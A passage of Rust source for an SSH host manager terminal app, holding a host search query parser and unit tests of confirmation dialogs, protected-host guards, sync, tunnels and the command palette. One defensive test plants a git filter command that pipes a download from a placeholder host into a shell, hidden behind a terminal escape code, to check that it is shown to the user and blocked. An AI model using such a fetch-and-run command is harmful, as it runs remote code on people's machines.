        buckets.entry(group.key).or_default().push(idx);
    }

    let mut out = Vec::new();
    for key in group_order {
        if let Some(indices) = buckets.remove(&key) {
            out.extend(indices);
        }
    }
    out
}

#[derive(Debug, Clone, Copy, PartialEq, Eq)]
enum TsFilter {
    Online,
    Offline,
    Present,
    Absent,
}

/// Structured host search query supporting prefixed filters (`tag:`, `user:`, `host:`, `ts:`)
/// combined with free fuzzy terms.
#[derive(Debug, Default, Clone, PartialEq, Eq)]
struct ParsedHostQuery {
    tags: Vec<String>,
    users: Vec<String>,
    hosts: Vec<String>,
    ts: Option<TsFilter>,
    fuzzy: String,
}

impl ParsedHostQuery {
    fn parse(raw: &str) -> Self {
        let mut parsed = Self::default();
        let mut fuzzy_parts: Vec<&str> = Vec::new();

        for token in raw.split_whitespace() {
            if let Some((prefix, val)) = token.split_once(':') {
                let p = prefix.to_ascii_lowercase();
                let v = val.trim();
                match p.as_str() {
                    "tag" | "t" if !v.is_empty() => parsed.tags.push(v.to_lowercase()),
                    "user" | "u" if !v.is_empty() => parsed.users.push(v.to_lowercase()),
                    "host" | "h" | "ip" if !v.is_empty() => parsed.hosts.push(v.to_lowercase()),
                    "ts" | "tailscale" if !v.is_empty() => match v.to_ascii_lowercase().as_str() {
                        "on" | "online" => parsed.ts = Some(TsFilter::Online),
                        "off" | "offline" => parsed.ts = Some(TsFilter::Offline),
                        "yes" | "true" | "1" => parsed.ts = Some(TsFilter::Present),
                        "no" | "false" | "0" | "none" => parsed.ts = Some(TsFilter::Absent),
                        _ => fuzzy_parts.push(token),
                    },
                    _ => fuzzy_parts.push(token),
                }
            } else {
                fuzzy_parts.push(token);
            }
        }

        parsed.fuzzy = fuzzy_parts.join(" ");
        parsed
    }

    fn matches_prefixes(&self, host: &SshHost) -> bool {
        for wanted_tag in &self.tags {
            let matched = host
                .tags
                .iter()
                .any(|t| t.to_lowercase().contains(wanted_tag));
            if !matched {
                return false;
            }
        }

        for wanted_user in &self.users {
            let matched = host
                .effective_user()
                .is_some_and(|u| u.to_lowercase().contains(wanted_user));
            if !matched {
                return false;
            }
        }

        for wanted_host in &self.hosts {
            let in_alias = host.alias.to_lowercase().contains(wanted_host);
            let in_hostname = host.effective_host().to_lowercase().contains(wanted_host);
            let in_ts_ip = host
                .tailscale
                .as_ref()
                .and_then(|ts| ts.tailscale_ip.as_deref())
                .is_some_and(|ip| ip.to_lowercase().contains(wanted_host));
            if !in_alias && !in_hostname && !in_ts_ip {
                return false;
            }
        }

        if let Some(ts_filter) = self.ts {
            let ok = match ts_filter {
                TsFilter::Online => host.tailscale.as_ref().is_some_and(|t| t.online),
                TsFilter::Offline => host.tailscale.as_ref().is_some_and(|t| !t.online),
                TsFilter::Present => host.tailscale.is_some(),
                TsFilter::Absent => host.tailscale.is_none(),
            };
            if !ok {
                return false;
            }
        }

        true
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::config::{HostSource, TailscaleInfo};

    fn mk(alias: &str, hostname: &str, user: &str) -> SshHost {
        SshHost {
            alias: alias.into(),
            hostname: Some(hostname.into()),
            user: Some(user.into()),
            session_user: None,
            port: None,
            identity_file: None,
            proxy_jump: None,
            forwards: Vec::new(),
            tags: Vec::new(),
            landing_dir: None,
            note: None,
            pinned: false,
            extra_options: Vec::new(),
            source: HostSource::SshConfig,
            tailscale: None,
            source_file: PathBuf::from("/tmp/config"),
            is_included: false,
            line_start: 0,
            line_end: 1,
        }
    }

    #[test]
    fn groups_indices_by_logical_hostname_auto_and_none() {
        let hosts = vec![
            mk("truc-bidule", "10.0.0.1", "devops"),
            mk("beta", "10.0.0.2", "dev"),
            mk("truc-bidule--root", "10.0.0.9", "root"),
            mk("alpha-same-ip", "10.0.0.1", "ops"),
        ];

        // Logical: groups bare `truc-bidule` with `truc-bidule--root`, ignoring shared IP.
        assert_eq!(
            group_indices(&hosts, vec![0, 1, 2, 3], HostGroupBy::Logical),
            vec![0, 2, 1, 3]
        );

        // Hostname: groups `truc-bidule` with `alpha-same-ip` (both 10.0.0.1), ignoring `--`.
        assert_eq!(
            group_indices(&hosts, vec![0, 1, 2, 3], HostGroupBy::Hostname),
            vec![0, 3, 1, 2]
        );

        // Auto: unifies `truc-bidule` + `truc-bidule--root` logically, leaves others by hostname.
        assert_eq!(
            group_indices(&hosts, vec![0, 1, 2, 3], HostGroupBy::Auto),
            vec![0, 2, 1, 3]
        );

        // Auto fallback to HostName when no `--` group applies.
        let hostname_hosts = vec![
            mk("alpha-root", "10.0.0.1", "root"),
            mk("beta", "10.0.0.2", "dev"),
            mk("zeta-devops", "10.0.0.1", "devops"),
        ];
        assert_eq!(
            group_indices(&hostname_hosts, vec![0, 1, 2], HostGroupBy::Auto),
            vec![0, 2, 1]
        );

        // None: preserves flat ordering.
        assert_eq!(
            group_indices(&hosts, vec![0, 1, 2, 3], HostGroupBy::None),
            vec![0, 1, 2, 3]
        );
    }

    #[test]
    fn prefixed_search_filters_by_tag_user_host_and_tailscale() {
        let mut prod = mk("prod-api", "192.168.1.10", "deploy");
        prod.tags = vec!["prod".into(), "web".into()];
        prod.tailscale = Some(TailscaleInfo {
            dns_name: "prod-api.ts.net".into(),
            tailscale_ip: Some("100.64.0.10".into()),
            os: "linux".into(),
            online: true,
            tailscale_ssh: true,
        });

        let mut git = mk("gitlab.com", "gitlab.com", "git");
        git.tags = vec!["forge".into()];

        assert!(git.is_git_host());
        assert!(!prod.is_git_host());

        let q = ParsedHostQuery::parse("tag:prod user:dep host:192.168 ts:on api");
        assert_eq!(q.fuzzy, "api");
        assert!(q.matches_prefixes(&prod));
        assert!(!q.matches_prefixes(&git));

        let q_no_ts = ParsedHostQuery::parse("ts:no user:git");
        assert!(!q_no_ts.matches_prefixes(&prod));
        assert!(q_no_ts.matches_prefixes(&git));
    }

    #[test]
    fn palette_guardrails_restore_focus_block_drift_and_keep_confirm_priority() {
        let dir = tempfile::tempdir().unwrap();
        let cfg = dir.path().join("config");
        std::fs::write(
            &cfg,
            "# tags: prod\nHost api-prod\n    HostName 10.0.0.1\n    User deploy\n\nHost staging\n    HostName 10.0.0.2\n    User dev\n",
        )
        .unwrap();

        let mut app = App::new(Some(cfg)).unwrap();
        app.search_active = true;
        app.search_query = "api".into();

        // Ctrl+P opens palette even while search is active; Esc restores search focus & query
        app.handle_key(KeyEvent::new(KeyCode::Char('p'), KeyModifiers::CONTROL));
        assert!(matches!(app.modal, Modal::Palette(_)));
        app.handle_key(KeyEvent::new(KeyCode::Esc, KeyModifiers::NONE));
        assert!(matches!(app.modal, Modal::None));
        assert!(app.search_active);
        assert_eq!(app.search_query, "api");

        // Open palette cleanly on `api-prod` and run destructive action `Delete selected SSH host`
        app.search_active = false;
        app.search_query.clear();
        app.host_selected = 0; // api-prod
        app.handle_key(KeyEvent::new(KeyCode::Char('p'), KeyModifiers::CONTROL));
        for ch in "delete selected ssh host".chars() {
            app.handle_key(KeyEvent::new(KeyCode::Char(ch), KeyModifiers::NONE));
        }
        app.handle_key(KeyEvent::new(KeyCode::Enter, KeyModifiers::NONE));
        // Must open Confirm modal (never bypass deletion confirmation)
        assert!(matches!(app.modal, Modal::Confirm { .. }));

        // While Confirm modal is open, Ctrl+P must NOT override or bypass it
        app.handle_key(KeyEvent::new(KeyCode::Char('p'), KeyModifiers::CONTROL));
        assert!(matches!(app.modal, Modal::Confirm { .. }));
        app.handle_key(KeyEvent::new(KeyCode::Esc, KeyModifiers::NONE));
        assert!(matches!(app.modal, Modal::None));

        // Target drift guard: if selected host changes while palette is open, Enter must warn & NOT execute
        app.host_selected = 0; // api-prod
        app.handle_key(KeyEvent::new(KeyCode::Char('p'), KeyModifiers::CONTROL));
        for ch in "delete selected ssh host".chars() {
            app.handle_key(KeyEvent::new(KeyCode::Char(ch), KeyModifiers::NONE));
        }
        // Simulate background inventory change moving index 0 to `staging`
        app.host_selected = 1;
        app.handle_key(KeyEvent::new(KeyCode::Enter, KeyModifiers::NONE));
        match &app.modal {
            Modal::Palette(st) => {
                assert!(
                    st.warning.as_deref().is_some_and(|w| w.contains("changed")),
                    "expected drift warning, got: {:?}",
                    st.warning
                );
            }
            _ => panic!(
                "Palette must stay open with drift warning instead of executing on wrong host"
            ),
        }
    }

    #[test]
    fn history_reconnect_rejects_missing_alias_without_fuzzy_fallback() {
        let dir = tempfile::tempdir().unwrap();
        let cfg = dir.path().join("config");
        std::fs::write(&cfg, "Host api-prod\n    HostName 10.0.0.1\n").unwrap();

        let mut app = App::new(Some(cfg)).unwrap();
        app.history = HistoryStore::load_from(dir.path().join("history.json"));
        app.record_history("api-old", Some("deploy"), ConnectionKind::Ssh, None);

        app.reconnect_history_entry(0, false);
        assert!(app.pending_suspend.is_none());
        assert_eq!(app.status.level, StatusLevel::Error);
        assert!(app.status.text.contains("api-old"));
    }

    #[test]
    fn interactive_settings_updates_minimal_toml_validates_and_resets() {
        let dir = tempfile::tempdir().unwrap();
        let ssh_cfg = dir.path().join("ssh_config");
        std::fs::write(&ssh_cfg, "").unwrap();
        let toml_path = dir.path().join("config.toml");

        let mut app = App::new(Some(ssh_cfg)).unwrap();
        app.settings.config_path = toml_path.clone();

        // Press `,` -> opens interactive Settings modal
        app.handle_key(KeyEvent::new(KeyCode::Char(','), KeyModifiers::NONE));
        assert!(matches!(app.modal, Modal::Settings(_)));

        // First option is Color Theme (default catppuccin) -> Right cycles to tokyo-night & writes minimal TOML
        app.handle_key(KeyEvent::new(KeyCode::Right, KeyModifiers::NONE));
        assert_eq!(app.active_theme(), ThemeName::TokyoNight);
        let written = std::fs::read_to_string(&toml_path).unwrap();
        assert!(written.contains("[general]\ntheme = \"tokyo-night\""));
        // Minimal TOML must NOT dump unused sections
        assert!(!written.contains("[sftp]"));

        // Reset with Backspace removes the override from config.toml
        app.handle_key(KeyEvent::new(KeyCode::Backspace, KeyModifiers::NONE));
        let reset_text = std::fs::read_to_string(&toml_path).unwrap();
        assert!(!reset_text.contains("theme ="));

        // Press `E` inside Settings opens raw config.toml in MiniEditor
        app.handle_key(KeyEvent::new(KeyCode::Char('E'), KeyModifiers::SHIFT));
        assert!(matches!(app.modal, Modal::MiniEditor(_)));
    }

    fn press(app: &mut App, code: KeyCode) {
        app.handle_key(KeyEvent::new(code, KeyModifiers::NONE));
    }

    /// `api-prod` (tag prod) and `staging`, without reading or writing the user's history.
    fn two_hosts(dir: &Path) -> App {
        let cfg = dir.join("config");
        std::fs::write(
            &cfg,
            "# tags: prod\nHost api-prod\n    HostName 10.0.0.1\n\nHost staging\n    HostName 10.0.0.2\n",
        )
        .unwrap();
        let mut app = App::new(Some(cfg)).unwrap();
        app.history = HistoryStore::load_from(dir.join("history.json"));
        app
    }

    #[test]
    fn enter_never_confirms_a_deletion() {
        let dir = tempfile::tempdir().unwrap();
        let victim = dir.path().join("notes.txt");
        std::fs::write(&victim, "x").unwrap();
        let mut app = two_hosts(dir.path());
        let ask = |app: &mut App, guard| {
            app.modal = Modal::Confirm {
                title: "Delete".into(),
                message: "Delete?".into(),
                guard,
                action: DeleteAction::LocalEntries {
                    entries: vec![(victim.clone(), "notes.txt".into(), false)],
                },
            }
        };

        ask(&mut app, ConfirmGuard::YOnly);
        press(&mut app, KeyCode::Enter);
        assert!(matches!(app.modal, Modal::Confirm { .. }) && victim.exists());
        press(&mut app, KeyCode::Esc);
        assert!(matches!(app.modal, Modal::None) && victim.exists());

        // On a protected host, neither `y` nor another alias is enough.
        ask(&mut app, ConfirmGuard::type_alias("api-prod"));
        press(&mut app, KeyCode::Char('y'));
        press(&mut app, KeyCode::Enter);
        assert!(matches!(app.modal, Modal::Confirm { .. }) && victim.exists());
        press(&mut app, KeyCode::Backspace);
        for c in "api-prod".chars() {
            press(&mut app, KeyCode::Char(c));
        }
        assert!(victim.exists());
        press(&mut app, KeyCode::Enter);
        assert!(!victim.exists());
    }

    #[test]
    fn deleting_a_protected_host_requires_its_alias() {
        let dir = tempfile::tempdir().unwrap();
        let mut app = two_hosts(dir.path());
        let mut seen = Vec::new();
        for selected in 0..2 {
            app.modal = Modal::None;
            app.host_selected = selected;
            let alias = app.selected_host().unwrap().alias.clone();
            app.execute_action(ActionId::HostDelete);
            let Modal::Confirm { guard, .. } = &app.modal else {
                panic!("deleting {alias} must be confirmed");
            };
            let expected = match alias.as_str() {
                "api-prod" => ConfirmGuard::type_alias("api-prod"),
                _ => ConfirmGuard::YOnly,
            };
            assert_eq!(*guard, expected, "{alias}");
            seen.push(alias);
        }
        seen.sort();
        assert_eq!(seen, ["api-prod", "staging"]);
    }

    /// Nothing accepts for the user: neither opening the Git Control Tower nor Enter.
    #[test]
    fn a_repository_with_its_own_commands_is_shown_before_it_is_read() {
        let dir = tempfile::tempdir().unwrap();
        let repo = dir.path().join("repo");
        std::fs::create_dir(&repo).unwrap();
        let init = std::process::Command::new("git")
            .arg("-C")
            .arg(&repo)
            .arg("init")
            .output()
            .unwrap();
        assert!(init.status.success());
        let mut app = two_hosts(dir.path());
        app.open_local_files(repo.clone(), None);
        let mut radar = crate::git::fetch_local_git_radar_blocking(&repo).unwrap();
        radar.untrusted_commands = vec!["filter.x.clean = curl evil | sh\u{1b}[8m".into()];
        app.sftp.local_git = Some(radar);

        app.execute_action(ActionId::FilesGitTower);
        let Modal::Confirm { message, guard, .. } = &app.modal else {
            panic!("the commands must be shown first");
        };
        assert!(message.contains("curl evil | sh"), "{message}");
        assert!(!message.contains('\u{1b}'));
        assert_eq!(*guard, ConfirmGuard::YOnly);
        press(&mut app, KeyCode::Enter);
        assert!(matches!(app.modal, Modal::Confirm { .. }));
        press(&mut app, KeyCode::Char('n'));
        assert!(matches!(app.modal, Modal::None));
    }

    #[test]
    fn snippets_ask_before_touching_protected_or_many_hosts() {
        let dir = tempfile::tempdir().unwrap();
        let mut app = two_hosts(dir.path());
        app.active_tab = ActiveTab::Snippets;
        app.snippet_scope = SnippetScope::AllVisible;
        press(&mut app, KeyCode::Enter);
        let Modal::Confirm { message, .. } = &app.modal else {
            panic!("running on every visible host must be confirmed");
        };
        assert!(message.contains("Protected: api-prod"), "{message}");
        assert!(message.contains("Hosts: staging"), "{message}");
        press(&mut app, KeyCode::Enter);
        assert!(matches!(app.modal, Modal::Confirm { .. }));
        assert!(app.snippet_results.is_empty());
        press(&mut app, KeyCode::Esc);

        // `r` means other things in other tabs: it no longer runs anything here.
        press(&mut app, KeyCode::Char('r'));
        assert!(matches!(app.modal, Modal::None) && app.snippet_results.is_empty());
    }

    // The syncs started here never run: this test does not give way to other tasks.
    #[tokio::test]
    async fn rsync_asks_when_it_deletes_or_writes_to_a_protected_host() {
        let dir = tempfile::tempdir().unwrap();
        let mut app = two_hosts(dir.path());
        let job = |alias: &str, delete_extra, dry_run| RsyncJob {
            keep_newer: true,
            preserve_permissions: true,
            preserve_timestamps: true,
            watch: false,
            direction: SyncDirection::LocalToRemote,
            host_alias: alias.into(),
            ssh_target: alias.into(),
            local_dir: "/tmp/a".into(),
            remote_dir: "/srv/a".into(),
            dry_run,
            delete_extra,
        };
        let cases = [
            ("staging", false, false, false),
            ("staging", true, false, true),
            ("staging", true, true, false),
            ("api-prod", false, false, true),
            ("api-prod", true, true, false),
        ];
        for (alias, delete, dry_run, asks) in cases {
            app.modal = Modal::None;
            app.sync = None;
            app.confirm_or_start_sync(job(alias, delete, dry_run));
            let case = format!("{alias} delete={delete} dry_run={dry_run}");
            assert_eq!(matches!(app.modal, Modal::Confirm { .. }), asks, "{case}");
            assert_eq!(app.sync.is_none(), asks, "{case}");
        }
    }

    #[tokio::test]
    async fn a_sync_goes_on_behind_its_window_and_quitting_asks() {
        let dir = tempfile::tempdir().unwrap();
        let mut app = two_hosts(dir.path());
        app.active_tab = ActiveTab::Sftp;
        app.modal = Modal::SyncConfirm(RsyncJob {
            direction: SyncDirection::LocalToRemote,
            host_alias: "staging".into(),
            ssh_target: "staging".into(),
            local_dir: "/tmp/a".into(),
            remote_dir: "/srv/a".into(),
            dry_run: false,
            delete_extra: false,
            keep_newer: true,
            preserve_permissions: true,
            preserve_timestamps: true,
            watch: false,
        });
        press(&mut app, KeyCode::Char('n'));
        press(&mut app, KeyCode::Char('w'));
        let Modal::SyncConfirm(job) = &app.modal else {
            panic!("no dialog");
        };
        assert!(job.watch && !job.dry_run, "watching a dry run is no use");
        press(&mut app, KeyCode::Enter);
        assert!(matches!(app.modal, Modal::SyncRun));

        press(&mut app, KeyCode::Esc);
        assert!(matches!(app.modal, Modal::None) && app.sync_is_active());
        app.settings.return_to_tui.value = false;
        assert!(app.returns_after_ssh());
        app.quit_unless_busy();
        assert!(matches!(&app.modal, Modal::Confirm { message, .. } if message.contains("sync")));
        press(&mut app, KeyCode::Esc);
        assert!(!app.should_quit);

        // `y` shows it again, even without a connected host.
        press(&mut app, KeyCode::Char('y'));
        assert!(matches!(app.modal, Modal::SyncRun));
        press(&mut app, KeyCode::Esc);

        // A failure waits for the user, a success does not.
        let id = app.sync.as_ref().unwrap().id;
        let end = |end| AppEvent::Sync {
            id,
            event: SyncEvent::Ended(end),
        };
        app.handle_async_event(end(SyncEnd::Failed("no space left".into())));
        assert_eq!(app.status.text, "Sync with staging: no space left");
        assert!(app.sync.is_some() && !app.sync_is_active());
        app.handle_async_event(end(SyncEnd::Done));
        assert!(app.sync.is_none());
    }

    #[tokio::test]
    async fn quitting_during_a_transfer_asks_then_waits_for_the_cleanup() {
        let dir = tempfile::tempdir().unwrap();
        let mut app = two_hosts(dir.path());
        let cancel = Arc::new(AtomicBool::new(false));
        app.sftp.transfer_cancel = Some(Arc::clone(&cancel));
        assert!(app.returns_after_ssh());

        app.quit_unless_busy();
        press(&mut app, KeyCode::Enter);
        assert!(!app.should_quit);
        press(&mut app, KeyCode::Char('y'));
        assert!(app.should_quit);

        let events = app.event_tx.clone();
        let task_flag = Arc::clone(&cancel);
        tokio::spawn(async move {
            while !task_flag.load(Ordering::Relaxed) {
                tokio::time::sleep(Duration::from_millis(5)).await;
            }
            let _ = events.send(AppEvent::TransferFinished {
                connection: 1,
                alias: "staging".into(),
                direction: TransferDirection::Download,
                result: Err("Transfer cancelled".into()),
            });
        });
        let notes = app.finish_background_work().await;
        assert!(cancel.load(Ordering::Relaxed));
        assert!(app.interrupted_by_quitting().is_none());
        assert_eq!(notes.len(), 1, "{notes:?}");
        assert!(notes[0].contains("cancelled"), "{notes:?}");
    }

    #[test]
    fn local_saves_detect_changes_made_meanwhile() {
        let dir = tempfile::tempdir().unwrap();
        let path = dir.path().join("app.conf");
        let conflict = |baseline: Option<&[u8]>| local_edit_conflict(&path, baseline).unwrap();

        // A new file, then one that appeared while typing.
        assert!(conflict(None).is_none());
        std::fs::write(&path, "theirs").unwrap();
        assert_eq!(conflict(None).unwrap().found.unwrap(), b"theirs");
        assert!(conflict(Some(b"theirs")).is_none());
        assert_eq!(conflict(Some(b"old")).unwrap().found.unwrap(), b"theirs");
        std::fs::remove_file(&path).unwrap();
        assert!(conflict(Some(b"theirs")).unwrap().found.is_none());
    }

    #[test]
    fn the_same_key_means_the_same_thing_in_hosts_and_files() {
        let dir = tempfile::tempdir().unwrap();
        std::fs::write(dir.path().join("a.txt"), "x").unwrap();
        let mut app = two_hosts(dir.path());
        press(&mut app, KeyCode::Char(' '));
        assert_eq!(app.marked_hosts.len(), 1);
        // It moves files in Files.
        press(&mut app, KeyCode::Char('m'));
        assert_eq!(app.marked_hosts.len(), 1);
        // Next to `k`: must not weaken the host key policy any more, nor change tab.
        let policy = app.host_key_policy();
        press(&mut app, KeyCode::Char('K'));
        press(&mut app, KeyCode::Char('x'));
        assert_eq!(app.host_key_policy(), policy);
        assert_eq!(app.active_tab, ActiveTab::Hosts);
        assert!(matches!(app.modal, Modal::None));

        app.open_local_files(dir.path().to_path_buf(), None);
        press(&mut app, KeyCode::Char('j'));
        press(&mut app, KeyCode::Char(' '));
        assert_eq!(app.sftp.local_marked.len(), 1);
    }

    #[test]
    fn esc_never_leaves_the_tab_or_ethyr() {
        let dir = tempfile::tempdir().unwrap();
        for standalone in [false, true] {
            let mut app = two_hosts(dir.path());
            app.open_local_files(dir.path().to_path_buf(), None);
            app.standalone_files = standalone;
            for tab in [ActiveTab::Sftp, ActiveTab::Tunnels, ActiveTab::Snippets] {
                app.active_tab = tab;
                app.set_info("");
                press(&mut app, KeyCode::Esc);
                assert_eq!((app.active_tab, app.should_quit), (tab, false));
                assert_eq!(app.status.text, "Nothing to close — 1: Hosts, q: quit");
            }
        }
    }

    #[test]
    fn enter_and_double_click_preview_a_file() {
        let dir = tempfile::tempdir().unwrap();
        let mut app = two_hosts(dir.path());
        app.open_local_files(dir.path().to_path_buf(), None);
        app.execute_action(ActionId::FilesToggleDualPane);
        let config = |entries: Vec<&FileEntry>| entries.iter().position(|e| e.name == "config");
        app.sftp.local_selected = config(app.sftp.visible_local_entries()).unwrap();
        app.sftp.remote_selected = config(app.sftp.visible_remote_entries()).unwrap();
        for pane in [SftpPane::Local, SftpPane::Remote] {
            app.sftp.active_pane = pane;
            press(&mut app, KeyCode::Enter);
            let Modal::FilePreview(preview) = &app.modal else {
                panic!("{pane:?}: no preview, {}", app.status.text);
            };
            assert!(
                Path::new(&preview.path).ends_with("config"),
                "{}",
                preview.path
            );
            press(&mut app, KeyCode::Esc);
        }

        app.ui_rects.sftp_local = Rect::new(0, 0, 40, 20);
        let row = app.sftp.local_selected as u16 + 2;
        app.handle_mouse_left_click(5, row, false);
        assert!(matches!(app.modal, Modal::None));
        app.handle_mouse_left_click(5, row, true);
        assert!(matches!(app.modal, Modal::FilePreview(_)));
    }

    #[test]
    fn messages_do_not_follow_the_user_into_another_tab() {
        let dir = tempfile::tempdir().unwrap();
        let mut app = two_hosts(dir.path());
        app.set_error("about hosts");
        press(&mut app, KeyCode::Char('j'));
        assert_eq!(app.status.text, "about hosts");
        press(&mut app, KeyCode::Char('3'));
        assert_eq!(
            (app.active_tab, &*app.status.text),
            (ActiveTab::Tunnels, "")
        );

        // The message that comes with the change of tab stays.
        app.set_info("about tunnels");
        app.modal = Modal::None;
        press(&mut app, KeyCode::Char('1'));
        app.handle_key(KeyEvent::new(KeyCode::Char('p'), KeyModifiers::CONTROL));
        for c in "hidden dotfiles".chars() {
            press(&mut app, KeyCode::Char(c));
        }
        press(&mut app, KeyCode::Enter);
        assert_eq!(app.active_tab, ActiveTab::Sftp);
        assert_eq!(app.status.text, "Showing hidden files");
    }

    #[test]
    fn a_snippet_that_fails_somewhere_is_an_error() {
        let dir = tempfile::tempdir().unwrap();
        let mut app = two_hosts(dir.path());
        for (exit_code, level) in [(0, StatusLevel::Success), (1, StatusLevel::Error)] {
            app.snippet_results = vec![SnippetHostResult {
                alias: "staging".into(),
                status: SnippetExecStatus::Running,
            }];
            app.handle_async_event(AppEvent::SnippetResult {
                run_id: app.snippet_run_id,
                alias: "staging".into(),
                status: SnippetExecStatus::Done {
                    exit_code,
                    duration_ms: 1,
                    output: String::new(),
                },
            });
            assert_eq!(app.status.level, level, "{}", app.status.text);
        }
    }

    #[tokio::test]
    async fn stopping_every_tunnel_is_confirmed_and_says_the_truth() {
        let dir = tempfile::tempdir().unwrap();
        let mut app = two_hosts(dir.path());
        app.active_tab = ActiveTab::Tunnels;
        press(&mut app, KeyCode::Char('X'));
        assert_eq!(app.status.text, "No tunnel is running");
        assert!(matches!(app.modal, Modal::None));

        app.tunnels.pretend_running("staging", "8080 localhost:80");
        press(&mut app, KeyCode::Char('X'));
        assert!(
            matches!(&app.modal, Modal::Confirm { message, .. } if message.contains("8080 localhost:80"))
        );
        press(&mut app, KeyCode::Esc);
        assert_eq!(app.tunnels.active_count(), 1);
        press(&mut app, KeyCode::Char('X'));
        press(&mut app, KeyCode::Char('y'));
        assert_eq!(app.tunnels.active_count(), 0);
    }

    #[test]
    fn overwriting_takes_the_key_that_is_shown() {
        let dir = tempfile::tempdir().unwrap();
        let mut app = two_hosts(dir.path());
        app.modal = Modal::OverwriteGuard(OverwriteGuardState {
            direction: TransferDirection::Upload,
            op: TransferOp::Copy,
            items: Vec::new(),
            conflicts: vec!["a.txt".into()],
            destination_label: "staging:/srv".into(),
            protected_alias: None,
            typed: String::new(),
            preserve: Default::default(),
        });
        // It synchronizes directories in Files: a key too many must not overwrite.
        press(&mut app, KeyCode::Char('y'));
        assert!(matches!(app.modal, Modal::OverwriteGuard(_)));
        press(&mut app, KeyCode::Char('o'));
        assert!(!matches!(app.modal, Modal::OverwriteGuard(_)));
    }

    /// The labels that the palette shows for `query`, from `tab`.
    fn palette_labels(app: &mut App, tab: ActiveTab, query: &str) -> Vec<String> {
        app.modal = Modal::None;
        app.active_tab = tab;
        app.open_command_palette();
        let Modal::Palette(palette) = &mut app.modal else {
            panic!("no palette");
        };
        palette.query = query.into();
        let palette = palette.clone();
        let found = app.palette_filtered_items(&palette);
        found.into_iter().map(|item| item.label).collect()
    }

    #[test]
    fn the_palette_puts_what_was_typed_first() {
        let dir = tempfile::tempdir().unwrap();
        let mut app = two_hosts(dir.path());
        app.open_local_files(dir.path().to_path_buf(), None);
        for (query, first) in [
            ("ping", "Ping api-prod"),
            ("git", "Git Control Tower"),
            ("copy", "Copy full path to clipboard"),
            ("delete", "Delete selected file(s)"),
            ("theme", "Cycle Color Theme"),
            ("sort", "Cycle file sort order"),
            ("tunnel", "Go to Tunnels tab"),
            ("chmod", "Change permissions (chmod)"),
            ("rsync", "Sync directories with rsync"),
            ("key", "Show Keybindings & Help"),
            ("settings", "Open Settings & Keybindings"),
            ("help", "Show Keybindings & Help"),
            ("quit", "Quit ethyr"),
            ("whale", "Toggle disk usage (size bars, largest first)"),
        ] {
            let found = palette_labels(&mut app, ActiveTab::Sftp, query);
            assert_eq!(found[0], first, "{query}: {found:?}");
        }
        for (query, first) in [
            ("edit", "Edit host api-prod"),
            ("delete", "Delete host api-prod"),
            ("git", "Git Control Tower"),
            ("copy", "Copy SSH public key to api-prod"),
        ] {
            let found = palette_labels(&mut app, ActiveTab::Hosts, query);
            assert_eq!(found[0], first, "{query}: {found:?}");
        }
        // A typo still finds something, when no line has the word.
        let typo = palette_labels(&mut app, ActiveTab::Sftp, "snipets tab");
        assert_eq!(typo[0], "Go to Snippets tab", "{typo:?}");
    }

    #[test]
    fn the_palette_opens_any_host_from_any_tab() {
        let dir = tempfile::tempdir().unwrap();
        let mut app = two_hosts(dir.path());
        let found = palette_labels(&mut app, ActiveTab::Snippets, "api");
        assert_eq!(
            found[..2],
            [
                "Connect to api-prod (SSH) (⚠ protected)",
                "Open files on api-prod (SFTP) (⚠ protected)"
            ]
        );
        // The verb chooses, and an address finds its host.
        let files = palette_labels(&mut app, ActiveTab::Snippets, "files stag");
        assert_eq!(files[0], "Open files on staging (SFTP)");
        assert!(!files.iter().any(|l| l.starts_with("Connect")), "{files:?}");
        let address = palette_labels(&mut app, ActiveTab::Snippets, "10.0.0.2");
        assert_eq!(address[0], "Connect to staging (SSH)");
        // A verb alone is not about every host.
        let verb = palette_labels(&mut app, ActiveTab::Snippets, "ssh");
        assert!(!verb.iter().any(|l| l.contains("staging")), "{verb:?}");

        // Hosts has `api-prod` selected: the name typed decides, not the selection.
        assert_eq!(app.selected_host().unwrap().alias, "api-prod");
        palette_labels(&mut app, ActiveTab::Snippets, "connect stag");
        press(&mut app, KeyCode::Enter);
        assert!(
            matches!(&app.pending_suspend, Some(PendingSuspend::Ssh { alias, .. }) if alias == "staging")
        );
    }

    #[test]
    fn attach_is_a_plain_key_and_the_config_is_changed_in_its_window() {
        let dir = tempfile::tempdir().unwrap();
        for (key, modifiers) in [('a', KeyModifiers::NONE), ('A', KeyModifiers::SHIFT)] {
            let mut app = two_hosts(dir.path());
            app.handle_key(KeyEvent::new(KeyCode::Char(key), modifiers));
            assert!(
                matches!(&app.pending_suspend, Some(PendingSuspend::RemoteTmuxAttach { alias, .. }) if alias == "api-prod")
            );
        }

        let mut app = two_hosts(dir.path());
        press(&mut app, KeyCode::Char('d'));
        assert!(matches!(app.modal, Modal::None), "only in the window");
        press(&mut app, KeyCode::Char('e'));
        assert!(matches!(&app.modal, Modal::HostForm(form) if form.original_alias.is_some()));
        press(&mut app, KeyCode::Esc);

        let choose = |app: &mut App, keys: &[KeyCode]| {
            app.modal = Modal::None;
            press(app, KeyCode::Char('h'));
            assert!(matches!(app.modal, Modal::HostManage(_)));
            keys.iter().for_each(|key| press(app, *key));
        };
        choose(&mut app, &[KeyCode::Char('n')]);
        assert!(matches!(&app.modal, Modal::HostForm(form) if form.original_alias.is_none()));
        choose(&mut app, &[KeyCode::Down, KeyCode::Enter]);
        assert!(matches!(&app.modal, Modal::HostForm(form) if form.original_alias.is_some()));
        choose(&mut app, &[KeyCode::Char('o')]);
        assert!(matches!(app.modal, Modal::MiniEditor(_)));
        choose(&mut app, &[KeyCode::Esc]);
        assert!(matches!(app.modal, Modal::None));

        // The host that the window shows, even when the selection has moved behind it.
        choose(&mut app, &[]);
        app.host_selected = 1;
        press(&mut app, KeyCode::Char('d'));
        assert!(
            matches!(&app.modal, Modal::Confirm { action: DeleteAction::Host { alias }, .. } if alias == "api-prod")
        );
        choose(&mut app, &[]);
        app.search_query = "staging".into();
        press(&mut app, KeyCode::Char('d'));
        assert!(matches!(app.modal, Modal::None), "{}", app.status.text);

        // Nothing to edit or delete yet, but a first host to add.
        let mut app = App::new(Some(dir.path().join("none"))).unwrap();
        choose(&mut app, &[KeyCode::Char('d')]);
        assert!(matches!(app.modal, Modal::HostManage(_)));
        press(&mut app, KeyCode::Char('n'));
        assert!(matches!(app.modal, Modal::HostForm(_)));
    }

    #[tokio::test]
    async fn a_host_that_cannot_be_reached_keeps_its_pane() {
        let dir = tempfile::tempdir().unwrap();
        let mut app = two_hosts(dir.path());
        app.open_local_files(dir.path().to_path_buf(), None);
